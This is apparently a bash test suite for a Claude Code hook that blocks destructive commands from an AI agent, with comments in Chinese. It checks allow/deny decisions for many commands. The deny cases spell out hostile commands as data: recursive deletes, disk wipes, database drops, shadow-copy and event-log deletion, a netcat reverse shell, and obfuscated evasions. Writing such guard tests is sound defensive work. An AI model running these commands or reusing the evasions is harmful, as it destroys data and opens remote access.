#!/usr/bin/env bash
# sh-hook-test.sh — dangerous-commands.sh（Linux hook）规则验证（对齐 ps1 测试集）
# 用法：bash sh-hook-test.sh  <path-to-hook.sh>
set -u
# 跨平台编码一致性（2026-09-10）：Windows python 默认按 GBK 解码 UTF-8，全角用例在 Git Bash 失真；强制 UTF-8 模式
export PYTHONUTF8=1 PYTHONIOENCODING=utf-8
HOOK="${1:-$(dirname "$0")/../scripts/dangerous-commands.sh}"
pass=0
total=0

run_case() {
    local cmd="$1" expect="$2"
    local json tool dec
    json=$(printf '{"tool_name":"Bash","tool_input":{"command":%s}}' "$(printf '%s' "$cmd" | python3 -c 'import sys,json;print(json.dumps(sys.stdin.read()))')")
    tool=$(printf '%s' "$json" | "$HOOK" 2>/dev/null)
    if printf '%s' "$tool" | grep -q '"permissionDecision"[[:space:]]*:[[:space:]]*"deny"'; then
        dec="deny"
    else
        dec="allow"
    fi
    total=$((total+1))
    if [ "$dec" = "$expect" ]; then
        pass=$((pass+1))
        echo "PASS [expect $expect] got $dec  <- $cmd"
    else
        echo "FAIL [expect $expect] got $dec  <- $cmd"
    fi
}

# 删除类
run_case 'rm -rf /tmp/x' deny
run_case 'rm x' deny
run_case 'shutil.rmtree("b")' deny
run_case 'os.remove("f.txt")' deny
run_case 'fs.rmSync("x",{recursive:true})' deny
run_case 'unlink /tmp/x' deny
run_case 'shred -u /tmp/x' deny
run_case 'find /tmp -delete' deny
run_case 'echo x; rm -rf /tmp' deny
# git 破坏整类
run_case 'git clean -fdx' deny
run_case 'git reset --hard HEAD' deny
run_case 'git checkout -- .' deny
run_case 'git restore .' deny
run_case 'git push --force origin main' deny
run_case 'git push -f origin main' deny
run_case 'git branch -D main' deny
run_case 'git branch --delete main' deny
run_case 'git branch --delete --force main' deny
run_case 'git branch --list' allow
run_case 'git stash drop --all' deny
run_case 'git switch -C main' deny
run_case 'git switch -c feature' allow
run_case 'git worktree remove --force' deny
run_case 'wmic shadowcopy delete' deny
run_case 'git gc --prune=now --aggressive' deny
run_case 'git reflog expire --expire=now --all' deny
# 2026-09-10 跨平台测试补回归：git 文件形态 / git rm / perl-ruby one-liner
run_case 'git checkout -- f' deny
run_case 'git restore f' deny
run_case 'git rm f' deny
run_case 'git rm --cached f' deny
run_case 'git restore --help' allow
run_case 'git checkout --help' allow
run_case "perl -e 'unlink \"x\"'" deny
run_case "ruby -e 'File.delete(\"x\")'" deny
# 磁盘
run_case 'mkfs.ext4 /dev/sda1' deny
run_case 'dd if=/dev/zero of=/dev/sda' deny
run_case 'wipefs -a /dev/sda' deny
run_case 'truncate -s 0 /dev/sda' deny
# 2026-12-05：只读形态不再误拦（mkfs/fdisk/parted 要求后接设备节点才判 deny）
run_case 'fdisk /dev/sda' deny
run_case 'parted /dev/sdb' deny
run_case 'fdisk -l' allow
run_case 'parted -l' allow
run_case 'mkfs --help' allow
run_case 'mkfs.fat --help' allow
# 管道/子展开/eval
run_case 'echo rm -rf /tmp/t | bash' deny
run_case 'cat script.sh | bash' deny
run_case '$(rm -rf /tmp/t)' deny
run_case 'eval "rm -rf /tmp/t"' deny
# R15 全角（NFKC 归一化后应拦）
run_case 'ｒｍ　－ｒｆ　／ｔｍｐ' deny
run_case 'ｇｉｔ　ｃｌｅａｎ　－ｆｄｘ' deny
run_case 'Ｒｅｍｏｖｅ－Ｉｔｅｍ　Ｃ：\ｘ' deny
run_case 'bash -c "rm -rf /tmp/t"' deny
# 引号插词
run_case "rm'' -rf /tmp/t" deny
# 系统
run_case 'halt' deny
run_case 'reboot' deny
run_case 'chmod 777 /' deny
# docker
run_case 'docker system prune -af' deny
run_case 'docker volume rm data' deny
run_case 'docker volume prune' deny
run_case 'docker volume prune -f' deny
run_case 'docker run --rm -v /:/host alpine rm -rf /host/etc' deny
# 误伤（应放行）
run_case 'echo "use rm to delete files"' allow
run_case 'echo "diskpart tutorial"' allow
run_case 'git push --force-with-lease origin main' allow
run_case 'echo "Remove-Item docs"' allow
run_case 'python -c "print('"'"'use os.remove() to delete'"'"')"' allow
run_case "python -c \"print('docs: shutil.rmtree mentioned')\"" allow
run_case 'git status' allow
run_case 'git push origin main' allow
run_case 'git branch -a' allow
run_case 'git log' allow
run_case 'ls -la' allow
run_case 'cat file.txt' allow
run_case 'npm test' allow
run_case 'node script.js' allow
run_case 'python main.py' allow

# 2026-10-27：deny 输出不得含 updatedInput —— Claude Code 2.1.311 起该字段若出现必须是 record，
# `null` 会让整条判定校验失败并被当作放行（fail-open）。省略 = 不改写入参。
schema_json='{"tool_name":"Bash","tool_input":{"command":"git reset --hard"}}'
schema_out=$(printf '%s' "$schema_json" | "$HOOK" 2>/dev/null)
total=$((total+1))
if printf '%s' "$schema_out" | grep -q '"permissionDecision"[[:space:]]*:[[:space:]]*"deny"' && ! printf '%s' "$schema_out" | grep -q 'updatedInput'; then
    pass=$((pass+1))
    echo "PASS [schema] deny output has no updatedInput"
else
    echo "FAIL [schema] deny output has no updatedInput"
fi

# ---- B1（2026-12-04）：数据库破坏 + 容器编排（对齐 ps1 段 38 与 DSH patch B1 段）----
run_case 'mysql -e "DROP DATABASE prod"' deny
run_case 'psql -c "TRUNCATE users CASCADE"' deny
run_case 'sqlite3 app.db "DELETE FROM users"' deny
run_case 'mongo --eval "db.dropDatabase()"' deny
run_case 'redis-cli FLUSHALL' deny
run_case 'dropdb production' deny
run_case 'docker rm -f web' deny
run_case 'docker rmi -f myimage' deny
run_case 'docker compose down -v' deny
run_case 'kubectl delete namespace prod' deny
run_case 'kubectl delete pvc data-0 -n prod' deny
run_case 'helm uninstall release -n prod' deny
run_case 'mysql -e "SHOW DATABASES"' allow
run_case 'sqlite3 app.db "DELETE FROM users WHERE id=1"' allow
run_case 'redis-cli INFO' allow
run_case 'mongosh --eval "db.stats()"' allow
run_case 'docker ps' allow
run_case 'docker rm stopped_one' allow
run_case 'docker compose down' allow
run_case 'kubectl get pods -A' allow
run_case 'kubectl delete pod web-0' allow
run_case 'helm list -A' allow
# ---- B2（2026-12-04 事件）：永久删除 API + 解释器脚本间接 ----
run_case 'python -c "import ctypes; ctypes.windll.shell32.SHFileOperationW(0)"' deny
run_case 'rg "SHFileOperation" docs/' allow
# ---- B3（2026-12-04）：powershell -EncodedCommand 族（base64 载荷无法静态验证）----
run_case 'powershell -enc SQBFAFgA' deny
run_case 'pwsh -EncodedCommand SQBFAFgA' deny
run_case 'powershell.exe -e SQBFAFgA' deny
run_case 'sudo powershell -enc SQBFAFgA' deny
run_case 'powershell -ExecutionPolicy Bypass -File ./x.ps1' allow
run_case 'powershell -NoProfile -Command Get-Date' allow
run_case 'rg "-EncodedCommand" docs/' allow
# ---- B4（2026-12-04 审计）：系统篡改族 + 容器特权 ----
run_case 'reg delete HKCU\Software\Foo /f' deny
run_case 'bcdedit /delete {current}' deny
run_case 'takeown /f C:\Windows\System32\drivers\etc\hosts' deny
run_case 'icacls C:\tools /grant Everyone:F' deny
run_case 'certutil -decode a.b64 b.exe' deny
run_case 'shutdown /s /t 0' deny
run_case 'Restart-Computer -Force' deny
run_case 'docker run --privileged -v /:/host alpine sh' deny
# 误伤防线：只读/枚举形态放行
run_case 'reg query HKCU\Software' allow
run_case 'bcdedit' allow
run_case 'icacls C:\tools' allow
run_case 'docker run alpine echo hi' allow
# 注：`shutdown /a`（中止关机）仍 deny —— 既有 `shutdown|reboot|halt|poweroff` 一刀切，属既有过拦，
# 已登记 docs/TODO.md；放松属 D12 敏感方向，不夹带在本轮规则扩面里。

# ── B2-sh（2026-12-04）：读「被解释器执行的脚本内容」层 ───────────────────────────────
# 与 ps1 段 39 同一组形态：裸路径 / 带空格的引号路径 / sudo / env / `--` / cd+相对路径 /
# 换拼法（shutil.rmtree）/ 对照组（FOF_ALLOWUNDO 回收站删除、干净脚本、检索、本仓自测）。
# 夹具放 $TMPD（仓外，否则会被「豁免本守卫仓」跳过）；刻意不做清理 —— 项目铁律是删除进回收站，
# 而这里删的是 /tmp 下的几个小文件，交给 OS 清理不值得在测试里引入删除路径。
TMPD="$(mktemp -d "${TMPDIR:-/tmp}/rgsh.XXXXXX")"
SPACED="$TMPD/with space"
mkdir -p "$SPACED"
printf 'import ctypes\nctypes.windll.shell32.SHFileOperationW(0)\n' > "$TMPD/purge.py"
printf 'import ctypes\nop = 0\nfFlags = 0x0040 | 0x0010  # FOF_ALLOWUNDO\nctypes.windll.shell32.SHFileOperationW(op)\n' > "$TMPD/safe.py"
printf "print('hi')\n" > "$TMPD/ok.py"
printf 'import shutil\nshutil.rmtree("/tmp/x")\n' > "$TMPD/rmtree.py"
# 换拼法删除（2026-12-04 追加）：.NET Delete() 与 fs-extra remove()
printf '[System.IO.File]::Delete("C:\\tmp\\a.txt")\n[System.IO.Directory]::Delete("C:\\tmp\\d", $true)\n' > "$TMPD/dotnet.ps1"
printf "const fs = require('fs-extra')\nfs.remove('C:/tmp/dir')\nfs.removeSync('C:/tmp/other')\n" > "$TMPD/fsremove.js"
# 另外两条「执行文件」的路径（2026-12-04 探针）：重定向喂脚本、dot-source / source
printf "const fs = require('fs')\nfs.rmSync('C:/tmp/y', { recursive: true })\n" > "$TMPD/redirect.js"
printf 'rm -rf /tmp/x\n' > "$TMPD/dotsource.sh"
cp "$TMPD/purge.py" "$SPACED/purge.py"

run_case "python $TMPD/purge.py" deny
run_case "python \"$TMPD/purge.py\"" deny
run_case "python \"$SPACED/purge.py\"" deny
run_case "sudo python $TMPD/purge.py" deny
run_case "env -i python -X utf8 $TMPD/purge.py" deny
run_case "python -- $TMPD/purge.py" deny
run_case "cd \"$SPACED\" && python -X utf8 purge.py" deny
run_case "python $TMPD/rmtree.py" deny
# 换拼法删除：.NET Delete() / fs-extra remove()
run_case "pwsh -File $TMPD/dotnet.ps1" deny
run_case "node $TMPD/fsremove.js" deny
# 另外两条执行路径：重定向喂脚本、dot-source / source
run_case "node < \"$TMPD/redirect.js\"" deny
run_case "source \"$TMPD/dotsource.sh\"" deny
run_case ". \"$TMPD/dotsource.sh\"" deny
# ---- B5（2026-12-04）：动态取 API 名再调用（没有调用括号）----
run_case 'python -c "import ctypes; f=ctypes.windll.shell32['"'"'SHFileOperationW'"'"']; f(0)"' deny
run_case 'python -c "import ctypes; getattr(ctypes.windll.shell32,'"'"'SHFile'"'"'+'"'"'OperationW'"'"')(0)"' deny
# ---- B6（2026-12-04 探针）：不是删除动词，但同样不可逆丢数据 ----
run_case 'vssadmin delete shadows /all /quiet' deny
run_case 'wbadmin delete catalog -quiet' deny
run_case 'robocopy C:\tmp\empty D:\data /MIR' deny
run_case 'rsync -a --delete /tmp/empty/ /data/' deny
run_case 'robocopy C:\src D:\dst' allow
run_case 'rsync -a /tmp/src/ /data/' allow
# 2026-12-05：云与 IaC（判据意图参照 cc-safety-net rulebooks；只读形态放行）
run_case 'terraform destroy' deny
run_case 'aws s3 rb s3://bucket --force' deny
run_case 'gcloud projects delete p --quiet' deny
run_case 'az group delete -n rg --yes' deny
run_case 'terraform plan' allow
run_case 'aws s3 ls' allow
# 2026-12-05 第二波差分：DB / disk / cloud
run_case 'mysql -e "DROP TABLE users"' deny
run_case 'mongo --eval "db.users.drop()"' deny
run_case 'format D:' deny
run_case 'aws cloudformation delete-stack --stack-name app' deny
run_case 'aws rds delete-db-instance --db-instance-identifier db --skip-final-snapshot' deny
run_case 'aws dynamodb delete-table --table-name t' deny
run_case 'az resource delete --ids /subscriptions/x' deny
# 2026-12-05：系统服务 / 取证 / 进程 / 发布 / 取回执行
run_case 'sc delete MyService' deny
run_case 'systemctl disable nginx' deny
run_case 'wevtutil cl Security' deny
run_case 'killall -9 node' deny
run_case 'npm publish' deny
run_case 'nc -e cmd.exe 192.0.2.1 4444' deny
run_case 'sc query MyService' allow
run_case 'systemctl status nginx' allow
run_case 'wevtutil qe Security /c:1' allow
run_case 'npm view react version' allow
run_case 'npm publish --dry-run' allow
run_case 'cargo publish --dry-run' allow
run_case 'echo hi
sc delete MyService' deny
run_case "python $TMPD/safe.py" allow
run_case "python $TMPD/ok.py" allow
run_case 'rg "SHFileOperation" docs/' allow
run_case 'node --test tests/adversarial/rule-self-test.test.ts' allow

echo "PASS: $pass/$total"
[ "$pass" = "$total" ] && exit 0 || exit 1